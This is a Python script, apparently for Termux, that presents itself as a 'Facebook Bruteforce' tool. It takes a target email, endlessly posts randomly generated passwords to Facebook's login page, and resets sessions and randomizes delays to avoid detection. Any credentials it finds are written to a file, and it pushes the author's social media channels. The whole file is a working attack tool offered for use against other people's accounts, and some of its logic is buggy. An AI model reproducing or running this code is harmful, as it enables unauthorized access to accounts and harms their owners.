#!/data/data/com.termux/files/usr/bin/python3
# -*- coding: utf-8 -*-
import os
import sys
import time
import requests
import random
import string
from bs4 import BeautifulSoup
import re

# Check and install required packages
def install_requirements():
    required = ["requests", "bs4"]
    for package in required:
        try:
            __import__(package)
        except ImportError:
            print(f"Installing {package}...")
            os.system(f"pip install {package}")
            print(f"✅ {package} installed")

install_requirements()

# YOUR SOCIAL MEDIA LINKS
YOUTUBE_URL = "https://www.youtube.com/@farazocreation9217"
FACEBOOK_URL = "https://www.facebook.com/share/1B3yni1EyZ/"

def display_intro():
    """Display mandatory subscription message and OPEN BOTH YOUTUBE & FACEBOOK"""
    print("\033[1;35m" + "="*65)
    print("           🔥 MUST SUBSCRIBE & FOLLOW BEFORE USING! 🔥")
    print("="*65 + "\033[0m")
    
    print('\n\033[1;97m[ACCOUNT]   WHAT YOU WAITING FOR GUYS SUBSCRIBE MY YOUTUBE CHANNEL')
    time.sleep(1)
    
    # FORCE OPEN YOUTUBE CHANNEL
    try:
        os.system(f'xdg-open "{YOUTUBE_URL}"')
        print('\033[1;92m✅ YouTube channel opened in browser! Please subscribe!\033[0m')
    except:
        print('\033[1;91m❌ Could not open YouTube automatically. Please visit manually:\033[0m')
        print(f'\033[1;93m{YOUTUBE_URL}\033[0m')
    
    time.sleep(2)
    
    print('\n\033[1;97m[ACCOUNT]   ALSO FOLLOW MY FACEBOOK PAGE FOR MORE TOOLS!')
    time.sleep(1)
    
    # FORCE OPEN FACEBOOK PAGE
    try:
        os.system(f'xdg-open "{FACEBOOK_URL}"')
        print('\033[1;92m✅ Facebook page opened in browser! Please follow!\033[0m')
    except:
        print('\033[1;91m❌ Could not open Facebook automatically. Please visit manually:\033[0m')
        print(f'\033[1;93m{FACEBOOK_URL}\033[0m')
    
    time.sleep(2)
    
    print('\n\033[1;96m[ACCOUNT]   WELCOME TO PR0FESS0R FARAZ ULTIMATE TOOL...')
    time.sleep(3)
    
    print("\033[1;36m📺 YOUTUBE CHANNEL:\033[0m")
    print(f"\033[1;33m{YOUTUBE_URL}\033[0m")
    print("\033[1;36m📱 FACEBOOK PAGE:\033[0m")
    print(f"\033[1;33m{FACEBOOK_URL}\033[0m")
    print("\033[1;35m" + "="*65)
    
    print("\033[1;32mPlease subscribe to my YouTube channel AND")
    print("follow my Facebook page to support my work!")
    print("="*65 + "\033[0m")
    
    # Countdown timer
    for i in range(10, 0, -1):
        print(f"\033[1;31m⏳ Starting in {i} seconds... (Please subscribe & follow!)\033[0m")
        time.sleep(1)
    
    print("\033[1;32m✅ Thank you for your support! Starting tool...\033[0m")
    time.sleep(2)
    os.system('clear')

class FacebookBruteforce:
    def __init__(self):
        self.session = requests.Session()
        self.headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'DNT': '1',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1',
        }
        self.session.headers.update(self.headers)
        self.delay = random.uniform(3, 7)
        self.attempt_count = 0
        self.found = False
        self.last_successful_request = time.time()
        
    def display_logo(self):
        """Display FARAZ logo with social media links"""
        logo = r"""
███████╗ █████╗ ██████╗  █████╗ ███████╗
██╔════╝██╔══██╗██╔══██╗██╔══██╗╚══███╔╝
█████╗  ███████║██████╔╝███████║  ███╔╝ 
██╔══╝  ██╔══██║██╔══██╗██╔══██║ ███╔╝  
██║     ██║  ██║██║  ██║██║  ██║███████╗
╚═╝     ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚══════╝
                                        
        FACEBOOK BRUTEFORCE v5.0
        BY PR0FESS0R FARAZ OFFICIAL
        """
        print("\033[1;31m" + logo + "\033[0m")
        print("\033[1;36m📺 YouTube:\033[0m \033[1;33m" + YOUTUBE_URL + "\033[0m")
        print("\033[1;36m📱 Facebook:\033[0m \033[1;33m" + FACEBOOK_URL + "\033[0m")
        print("\033[1;35m" + "="*65)
        print("🔥 DOUBLE PROMOTION | 🚫 NO PROXIES")
        print("="*65 + "\033[0m")
        
    def generate_password(self):
        """Generate random passwords with different patterns"""
        patterns = [
            # Simple patterns
            lambda: ''.join(random.choice(string.ascii_lowercase) for _ in range(8)),
            lambda: ''.join(random.choice(string.ascii_uppercase) for _ in range(8)),
            lambda: ''.join(random.choice(string.ascii_letters) for _ in range(10)),
            
            # Alphanumeric patterns
            lambda: ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(12)),
            lambda: f"{random.choice(['password', 'admin', 'root', 'user'])}{random.randint(1000, 9999)}",
            lambda: f"{random.choice(['love', 'secret', 'hello', 'welcome'])}{random.randint(100, 999)}",
            
            # Complex patterns
            lambda: f"{random.choice(['123', '456', '789', '000'])}{random.choice(['!', '@', '#', '$'])}",
            lambda: ''.join(random.choice(string.ascii_letters + string.digits + '!@#$%^&*') for _ in range(14)),
            
            # Common password patterns
            lambda: f"{random.choice(['qwerty', 'asdfgh', 'zxcvbn'])}{random.randint(100, 999)}",
            lambda: f"{random.choice(['ilove', 'forever', 'angel', 'dream'])}{random.randint(1, 99)}",
        ]
        
        return random.choice(patterns)()
    
    def get_login_data(self):
        """Get Facebook login form data with better error handling"""
        try:
            url = 'https://www.facebook.com/login.php'
            response = self.session.get(url, timeout=15)
            
            if response.status_code != 200:
                print(f"\033[1;31m❌ Facebook returned status: {response.status_code}\033[0m")
                return None
                
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Find the login form
            form = soup.find('form', {'id': 'login_form'})
            if not form:
                # Try alternative form selectors
                form = soup.find('form', {'method': 'post'})
                if not form:
                    print("\033[1;31m❌ Could not find login form\033[0m")
                    return None
            
            data = {}
            for input_tag in form.find_all('input'):
                name = input_tag.get('name')
                value = input_tag.get('value', '')
                if name:
                    data[name] = value
            
            return data
            
        except requests.exceptions.RequestException as e:
            print(f"\033[1;31m❌ Network error: {e}\033[0m")
            return None
        except Exception as e:
            print(f"\033[1;31m❌ Unexpected error: {e}\033[0m")
            return None
    
    def attempt_login(self, email, password):
        """Attempt to login to Facebook with better error handling"""
        try:
            login_data = self.get_login_data()
            if not login_data:
                print("\033[1;33m⚠️  Retrying login data retrieval...\033[0m")
                time.sleep(5)
                login_data = self.get_login_data()
                if not login_data:
                    return False
            
            # Add credentials to form data
            login_data['email'] = email
            login_data['pass'] = password
            
            # Add additional required fields if missing
            if 'lsd' not in login_data:
                login_data['lsd'] = 'AVrbl5v_'
            if 'jazoest' not in login_data:
                login_data['jazoest'] = '2657'
            
            # Make the login request
            response = self.session.post(
                'https://www.facebook.com/login.php',
                data=login_data,
                allow_redirects=True,
                timeout=20
            )
            
            self.last_successful_request = time.time()
            return self.check_login_success(response, password)
            
        except requests.exceptions.RequestException as e:
            print(f"\033[1;31m❌ Login request failed: {e}\033[0m")
            return False
        except Exception as e:
            print(f"\033[1;31m❌ Unexpected login error: {e}\033[0m")
            return False
    
    def check_login_success(self, response, password):
        """Check if login was successful with improved detection"""
        # Check response URL for success indicators
        response_url = response.url.lower()
        response_text = response.text.lower()
        
        # Success indicators
        success_patterns = [
            'facebook.com/home',
            'facebook.com/?sk=welcome',
            'fb_dtsg',
            'c_user=',
            'xs=',
            'two-factor',
            'security code',
            'find friends',
            'newsfeed'
        ]
        
        # Failure indicators
        failure_patterns = [
            'login.php',
            'login_attempt',
            'incorrect',
            'invalid',
            'error',
            'try again',
            'locked'
        ]
        
        # Check for success patterns
        for pattern in success_patterns:
            if pattern in response_url or pattern in response_text:
                print(f"\n\033[1;32m🎉 SUCCESS! Password found: {password}\033[0m")
                print(f"\033[1;36m📧 Email: {email}\033[0m")
                print(f"\033[1;36m🔑 Password: {password}\033[0m")
                
                # Display social media links again on success
                print("\033[1;35m" + "="*65)
                print("💖 Thanks for using my tool! Please support:")
                print(f"📺 YouTube: {YOUTUBE_URL}")
                print(f"📱 Facebook: {FACEBOOK_URL}")
                print("="*65 + "\033[0m")
                
                return True
        
        # Check for failure patterns
        for pattern in failure_patterns:
            if pattern in response_url or pattern in response_text:
                return False
        
        # Check cookies for authentication
        cookies = str(response.cookies)
        if 'c_user' in cookies or 'xs=' in cookies:
            print(f"\n\033[1;32m🎉 SUCCESS! Password found: {password}\033[0m")
            print(f"\033[1;36m📧 Email: {email}\033[0m")
            print(f"\033[1;36m🔑 Password: {password}\033[0m")
            
            # Display social media links again on success
            print("\033[1;35m" + "="*65)
            print("💖 Thanks for using my tool! Please support:")
            print(f"📺 YouTube: {YOUTUBE_URL}")
            print(f"📱 Facebook: {FACEBOOK_URL}")
            print("="*65 + "\033[0m")
            
            return True
        
        # If unclear, assume failure but don't print error
        return False
    
    def bruteforce_attack(self, email):
        """Main bruteforce attack with improved error handling"""
        self.display_logo()
        
        print(f"\033[1;35m📧 Target: {email}\033[0m")
        print("\033[1;33m⚡ Starting infinite password generation...\033[0m")
        print("\033[1;31m💀 Press Ctrl+C to stop the attack\033[0m")
        print("="*65)
        
        try:
            while not self.found:
                password = self.generate_password()
                self.attempt_count += 1
                
                print(f"\033[1;37mAttempt {self.attempt_count}: \033[1;33m{password}\033[0m")
                
                if self.attempt_login(email, password):
                    self.found = True
                    # Save successful combination
                    with open('success.txt', 'w') as f:
                        f.write(f"Email: {email}\nPassword: {password}\n")
                    print("\033[1;32m✅ Credentials saved to success.txt\033[0m")
                    break
                
                # Adaptive delay based on recent success
                current_time = time.time()
                if current_time - self.last_successful_request > 30:
                    # If no successful requests for 30 seconds, increase delay
                    delay = random.uniform(5, 10)
                    print(f"\033[1;33m⏳ Longer delay: {delay:.1f}s\033[0m")
                else:
                    delay = random.uniform(2, 5)
                
                time.sleep(delay)
                
                # Reset session every 50 attempts to avoid detection
                if self.attempt_count % 50 == 0:
                    print("\033[1;34m🔄 Resetting session to avoid detection...\033[0m")
                    self.session = requests.Session()
                    self.session.headers.update(self.headers)
                    time.sleep(3)
        
        except KeyboardInterrupt:
            print("\n\033[1;31m⏹️  Attack interrupted by user\033[0m")
            print(f"\033[1;33mTotal attempts: {self.attempt_count}\033[0m")
            
            # Show social media links on exit too
            print("\033[1;35m" + "="*65)
            print("👋 Thanks for using! Don't forget to subscribe & follow!")
            print(f"📺 YouTube: {YOUTUBE_URL}")
            print(f"📱 Facebook: {FACEBOOK_URL}")
            print("="*65 + "\033[0m")
            
        except Exception as e:
            print(f"\033[1;31m💥 Critical error: {e}\033[0m")

if __name__ == "__main__":
    # Show mandatory subscription message and OPEN BOTH YOUTUBE & FACEBOOK
    display_intro()
    
    # Get target email
    email = input("\033[1;36mEnter target email/username: \033[0m").strip()
    if not email:
        print("❌ Email cannot be empty!")
        sys.exit(1)
    
    # Start attack
    fb_brute = FacebookBruteforce()
    
    print("\033[1;33m🎯 Starting attack in 3 seconds...\033[0m")
    time.sleep(3)
    
    try:
        fb_brute.bruteforce_attack(email)
    except Exception as e:
        print(f"\033[1;31m💥 Fatal error: {e}\033[0m")
